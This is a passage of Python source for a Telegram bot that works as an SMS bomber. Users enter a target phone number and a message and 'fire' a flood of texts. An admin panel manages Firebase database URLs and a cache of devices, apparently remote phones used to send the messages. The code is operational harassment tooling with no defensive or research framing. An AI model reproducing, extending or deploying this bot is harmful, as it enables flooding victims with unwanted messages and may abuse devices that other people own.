        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "bomb_confirm", "target": target, "message": text, "last_seen": time.time()}
        save_sessions(sessions)
        replace_ui(chat_id,
                   f"⚡ 𝘽𝙇𝘼𝙎𝙏𝙀𝙍\n━━━━━━━━━━━━━━━━━━━━━━\n"
                   f"📞 𝙏𝘼𝙍𝙂𝙀𝙏 : {target}\n"
                   f"💬 𝙈𝙀𝙎𝙎𝘼𝙂𝙀 : {text}\n"
                   f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                   f"🚀 𝙋𝙍𝙀𝙎𝙎 𝙎𝙏𝘼𝙍𝙏",
                   reply_markup=start_keyboard())
        return {"status": "success"}

    if callback and text == "bomb_confirm_start":
        target = session.get("target")
        message_text = session.get("message")
        if not target or not message_text:
            sessions[chat_id]["state"] = "idle"
            save_sessions(sessions)
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "❌ Expired"})
            replace_ui(chat_id, "❌ 𝙀𝙭𝙥𝙞𝙧𝙚𝙙", reply_markup=main_menu_keyboard())
            return {"status": "success"}

        kill_runner()
        time.sleep(0.1)

        started = int(time.time())
        fire_timeout = get_fire_timeout()
        status_data = {"type": "sms", "target_mobile": target, "messages": [message_text],
                       "status": "active", "chat_id": chat_id, "started_at": started,
                       "timeout_until": started + fire_timeout}
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)

        result = send(chat_id, progress_message(status_data), reply_markup=stop_keyboard())
        if isinstance(result, dict) and result.get("result"):
            status_data["progress_message_id"] = result["result"].get("message_id")
        save_status(status_data)
        spawn_runner()
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🚀 FIRING!"})
        return {"status": "success"}

    # ===== STOP =====
    if text in ("/stop", "stop_sending") or text.startswith("stop_sending"):
        status = load_status()
        was_active = status.get("status") == "active"

        if was_active:
            status["status"] = "stopped"
            status["stopped_at"] = int(time.time())
            save_status(status)

        kill_runner()

        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "idle", "last_seen": time.time()}
        save_sessions(sessions)

        if callback:
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "🛑 STOPPED!"})

        if was_active:
            finalize_to_start_prompt(chat_id, status, completed_normally=False)
        else:
            send(chat_id, main_menu_text(), reply_markup=main_menu_keyboard())
        _flush_cache(force=True)
        return {"status": "success"}

    if admin and callback and text == "admin_users":
        users_list = "\n".join([f"{u.get('status','?')[:4].upper()} {uid}" for uid, u in users.items()])
        replace_ui(chat_id, f"👥 Users:\n{users_list}", reply_markup=admin_panel_keyboard())
        return {"status": "success"}

    if admin and callback and text == "admin_firebase":
        urls = configured_firebase_urls()
        urls_text = "❌ No URLs configured" if not urls else "🔥 DBs:\n" + "\n".join([f"{i+1}. {url}" for i, url in enumerate(urls)])
        fb_btns = {"inline_keyboard": [
            [{"text": "📄 Upload TXT", "callback_data": "fb_upload_txt", "style": "primary"}],
            [{"text": "➕ Add URL", "callback_data": "fb_add", "style": "success"}],
            [{"text": "❌ Remove URL", "callback_data": "fb_remove", "style": "danger"}],
            [{"text": "📊 Test", "callback_data": "fb_test", "style": "primary"}],
            [{"text": "🔙 Back", "callback_data": "cfg_back", "style": "success"}]
        ]}
        replace_ui(chat_id, f"{urls_text}\n\nTotal: {len(urls)}", reply_markup=fb_btns)
        return {"status": "success"}

    if admin and callback and text == "fb_upload_txt":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "waiting_txt_upload", "role": "admin", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "📄 Upload TXT"})
        replace_ui(chat_id,
                   f"📄 𝙐𝙋𝙇𝙊𝘼𝘿 𝙁𝙄𝙍𝙀𝘽𝘼𝙎𝙀 𝙇𝙄𝙎𝙏\n"
                   f"━━━━━━━━━━━━━━━━━━━━━━\n\n"
                   f"📎 𝙎𝙚𝙣𝙙 𝙖 .𝙩𝙭𝙩 𝙛𝙞𝙡𝙚 𝙬𝙞𝙩𝙝 𝙤𝙣𝙚 𝙐𝙍𝙇 𝙥𝙚𝙧 𝙡𝙞𝙣𝙚\n"
                   f"𝙤𝙧 𝙘𝙤𝙢𝙢𝙖-𝙨𝙚𝙥𝙖𝙧𝙖𝙩𝙚𝙙\n\n"
                   f"𝙀𝙭𝙖𝙢𝙥𝙡𝙚:\n"
                   f"https://xxx.firebaseio.com\n"
                   f"https://yyy.firebaseio.com\n\n"
                   f"✅ 𝙉𝙤 𝙡𝙞𝙢𝙞𝙩 — 𝙖𝙡𝙡 𝙬𝙞𝙡𝙡 𝙗𝙚 𝙡𝙤𝙖𝙙𝙚𝙙",
                   reply_markup=cancel_keyboard())
        return {"status": "success"}

    if admin and callback and text == "fb_add":
        sessions[chat_id] = {**sessions.get(chat_id, {}), "state": "adding_firebase", "role": "admin", "last_seen": time.time()}
        save_sessions(sessions)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "Add URL"})
        replace_ui(chat_id, "🔥 Send Firebase URL(s), comma-separated:", reply_markup=cancel_keyboard())
        return {"status": "success"}

    if admin and state == "adding_firebase" and text and not text.startswith("/"):
        urls = [u.strip().rstrip("/") for u in text.split(",") if u.strip()]
        if not urls or any(not re.match(r"^https?://", u) for u in urls):
            replace_ui(chat_id, "❌ Invalid format", reply_markup=cancel_keyboard())
            return {"status": "success"}
        settings = load_settings()
        existing = settings.get("firebase_urls", [])
        new_urls = list(set(existing + urls))
        settings["firebase_urls"] = new_urls
        save_settings(settings)
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        replace_ui(chat_id, f"✅ Added\n\nTotal: {len(new_urls)}", reply_markup=admin_panel_keyboard())
        _flush_cache(force=True)
        with REFRESH_LOCK:
            DEVICES_CACHE["devices"] = []
            LAST_REFRESH_TIME["time"] = 0
        return {"status": "success"}

    if admin and callback and text == "fb_remove":
        urls = configured_firebase_urls()
        if not urls:
            replace_ui(chat_id, "❌ No URLs", reply_markup=admin_panel_keyboard())
            telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "None"})
            return {"status": "success"}
        rm_btns = {"inline_keyboard": [[{"text": f"❌ {url[:35]}", "callback_data": f"fb_rm_{i}", "style": "danger"}] for i, url in enumerate(urls)]}
        rm_btns["inline_keyboard"].append([{"text": "🔙 Back", "callback_data": "cfg_back", "style": "success"}])
        replace_ui(chat_id, "Select URL:", reply_markup=rm_btns)
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "OK"})
        return {"status": "success"}

    if admin and callback and text.startswith("fb_rm_"):
        idx = int(text.split("_")[-1])
        settings = load_settings()
        urls = settings.get("firebase_urls", [])
        if 0 <= idx < len(urls):
            urls.pop(idx)
            settings["firebase_urls"] = urls
            save_settings(settings)
            _flush_cache(force=True)
        replace_ui(chat_id, "🔐 CONTROL CENTER\n\n" + get_admin_stats(), reply_markup=admin_panel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "Removed!"})
        return {"status": "success"}

    if admin and callback and text == "fb_test":
        urls = configured_firebase_urls()
        if not urls:
            replace_ui(chat_id, "❌ No URLs", reply_markup=admin_panel_keyboard())
            return {"status": "success"}
        test_text = "🧪 TESTING...\n\n"
        for i, url in enumerate(urls, 1):
            result = firebase_request(f"{url.rstrip('/')}/clients.json", timeout=4)
            test_text += f"{i}. {'✅ OK' if result is not None else '❌ FAIL'} - {url}\n"
        replace_ui(chat_id, test_text, reply_markup=admin_panel_keyboard())
        telegram_request("answerCallbackQuery", {"callback_query_id": callback.get("id"), "text": "Done"})
        return {"status": "success"}

    if admin and state == "waiting_txt_upload" and text and not text.startswith("/"):
        sessions[chat_id]["state"] = "idle"
        save_sessions(sessions)
        replace_ui(chat_id, "❌ 𝙉𝙤 𝙏𝙓𝙏 𝙛𝙞𝙡𝙚 𝙧𝙚𝙘𝙚𝙞𝙫𝙚𝙙\n\n📎 Please upload a .txt file", reply_markup=admin_panel_keyboard())
        return {"status": "success"}

    send(chat_id, "🤖 Use /start", reply_markup=main_menu_keyboard())
    return {"status": "success"}


# ============ RENDER HEALTH CHECK ============
_health_app = Flask("health")
_health_lock = threading.Lock()
_health_started = False


@_health_app.route("/health", methods=["GET"])
def _health_endpoint():
    return Response("OK", status=200, mimetype="text/plain")


@_health_app.route("/", methods=["GET"])
def _health_root():
    return Response("OK", status=200, mimetype="text/plain")


def _run_health_server():
    port = int(os.environ.get("PORT", 10000))
    host = os.environ.get("HEALTH_HOST", "0.0.0.0")
    try:
        log(f"🩺 Health server listening on {host}:{port} → /health")
        _health_app.run(host=host, port=port, debug=False, use_reloader=False, threaded=True)
    except Exception as exc:
        log(f"health server error: {exc}")


def start_health_server():
    global _health_started
    with _health_lock:
        if _health_started:
            return
        _health_started = True
    t = threading.Thread(target=_run_health_server, name="health-server", daemon=True)
    t.start()


def _health_sig_handler(signum, _frame):
    log(f"received signal {signum} — shutting down")
    try:
        _flush_cache(force=True)
    except Exception:
        pass
    raise SystemExit(0)


atexit.register(lambda: _flush_cache(force=True))


def polling_loop():
    log("Starting bot polling loop")
    try:
        if LOCK_FILE.exists():
            LOCK_FILE.unlink()
            log("🧹 Cleaned stale runner.lock")
    except OSError:
        pass

    if not admin_chat_id():
        log("⚠️ ADMIN_CHAT_ID not set — admin features disabled until configured")
    try:
        bot_token()
    except RuntimeError as exc:
        log(f"❌ {exc}")
        raise SystemExit(1)

    telegram_request("deleteWebhook", {"drop_pending_updates": True})
    me = telegram_request("getMe", {})
    if not me or not me.get("ok"):
        log(f"❌ getMe FAILED — {me}")
        raise SystemExit(1)
    log(f"✅ Bot: @{me.get('result', {}).get('username', '?')}")

    _get_users()
    _get_sessions()
    _get_status()
    _get_settings()
    _get_bot_status()
    _get_protected()
    _get_pending()
    threading.Thread(target=background_maintenance, daemon=True).start()

    drained = telegram_request("getUpdates", {"offset": -1, "timeout": 0}, timeout=10)
    offset = 0
    if drained and drained.get("ok") and drained.get("result"):
        offset = int(drained["result"][-1].get("update_id", 0)) + 1

    print("✅ Bot started (Polling mode)", flush=True)
    while True:
        try:
            result = telegram_request("getUpdates",
                                      {"timeout": 25, "offset": offset, "allowed_updates": ["message", "callback_query"]},
                                      timeout=35)
            if not result or not result.get("ok"):
                time.sleep(2)
                continue
            for update in result.get("result", []):
                offset = max(offset, int(update.get("update_id", 0)) + 1)
                try:
                    handle_update(update)
                except Exception as exc:
                    log(f"update handler error: {exc}\n{traceback.format_exc()}")
        except KeyboardInterrupt:
            break
        except Exception as exc:
            log(f"polling loop error: {exc}")
            time.sleep(2)


class WebhookHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        body = b'{"status":"ok"}'
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        try:
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length)
            if _HAS_ORJSON:
                update = orjson.loads(raw)
            else:
                update = json.loads(raw.decode("utf-8", "replace"))
            result = handle_update(update)
            if _HAS_ORJSON:
                body = orjson.dumps(result)
            else:
                body = json.dumps(result).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
        except Exception:
            body = b'{"status":"error"}'
            self.send_response(500)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(body)

    def log_message(self, *_args):
        pass


class ReusableHTTPServer(ThreadingHTTPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    mode = sys.argv[1] if len(sys.argv) > 1 else os.getenv("RUN_MODE", "polling")

    if mode in ("polling", "webhook"):
        signal.signal(signal.SIGTERM, _health_sig_handler)
        signal.signal(signal.SIGINT, _health_sig_handler)
        start_health_server()

    if mode == "runner":
        runner_loop()
    elif mode == "polling":
        polling_loop()
    elif mode == "webhook":
        _get_users()
        _get_sessions()
        _get_status()
        _get_settings()
        _get_bot_status()
        _get_protected()
        _get_pending()
        threading.Thread(target=background_maintenance, daemon=True).start()
        host, port = os.getenv("HOST", "0.0.0.0"), int(os.getenv("PORT", "8080"))
        print(f"✅ Webhook on {host}:{port}")
        try:
            ReusableHTTPServer((host, port), WebhookHandler).serve_forever()
        except OSError as exc:
            if getattr(exc, "errno", None) == 98:
                print(f"Port {port} in use")
                raise SystemExit(0)
            raise
    else:
        print(f"Usage: {Path(__file__).name} [polling|webhook|runner]", file=sys.stderr)
        raise SystemExit(2)


if __name__ == "__main__":
    main()
